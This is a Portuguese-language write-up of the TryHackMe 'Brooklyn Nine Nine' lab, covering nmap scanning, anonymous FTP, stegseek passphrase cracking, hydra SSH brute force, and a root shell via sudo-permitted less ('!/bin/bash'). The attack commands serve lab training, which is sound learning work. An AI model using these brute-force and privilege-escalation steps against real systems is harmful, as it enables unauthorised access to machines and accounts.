# Brooklyn Nine Nine — TryHackMe

- **Plataforma:** TryHackMe
- **Objetivo:** Obter acesso inicial, escalar privilégios até `root` e capturar a flag.
- **Data:** 05/11/2026 *(extraída dos logs do Nmap e Hydra)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 10.66.143.230
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-05 06:01 -0500
Nmap scan report for 10.66.143.230
Host is up (0.14s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

## 2. Enumeração (FTP e Esteganografia)

Testei o acesso anônimo ao FTP, que funcionou. Lá encontrei o arquivo `note_to_jake`:

```text
From Amy,

Jake please change your password. It is too weak and holt will be mad if someone hacks into the nine nine
```

Na página web, havia apenas uma imagem (`brooklyn99.jpg`). Baixei-a com `wget` e tentei extrair conteúdo oculto com `steghide`, mas exigia senha. Usei então o `stegseek`:

```bash
stegseek brooklyn99.jpg /usr/share/wordlists/rockyou.txt
```

```text
[i] Found passphrase: "admin"
[i] Original filename: "note.txt".
[i] Extracting to "brooklyn99.jpg.out".
```

O arquivo `note.txt` exibia a senha do Holt (`fluffydog12@ninenine`), porém ela não funcionou no SSH nem no FTP com os testes realizados.

## 3. Acesso Inicial (Força Bruta no SSH)

Lembrando da dica sobre a senha fraca do usuário `jake`, executei força bruta no SSH com o `hydra`:

```bash
hydra -l jake -P /usr/share/wordlists/rockyou.txt ssh://10.66.143.230 -t 16
```

```text
[22][ssh] host: 10.66.143.230   login: jake   password: 987654321
1 of 1 target successfully completed, 1 valid password found
Hydra finished at 2026-11-05 06:13:31
```

## 4. Escalação de Privilégios

Conectado via SSH como `jake`, verifiquei as permissões de `sudo`:

```bash
sudo -l
```

```text
User jake may run the following commands on brookly_nine_nine:
    (ALL) NOPASSWD: /usr/bin/less
```

Com o `less` rodando como `root`, já foi possível ler a flag diretamente:

- **Flag de root:** `<FLAG_REDACTED>`

Além disso, para obter uma shell `root` interativa a partir do próprio `less`, basta digitar:

```text
!/bin/bash
```
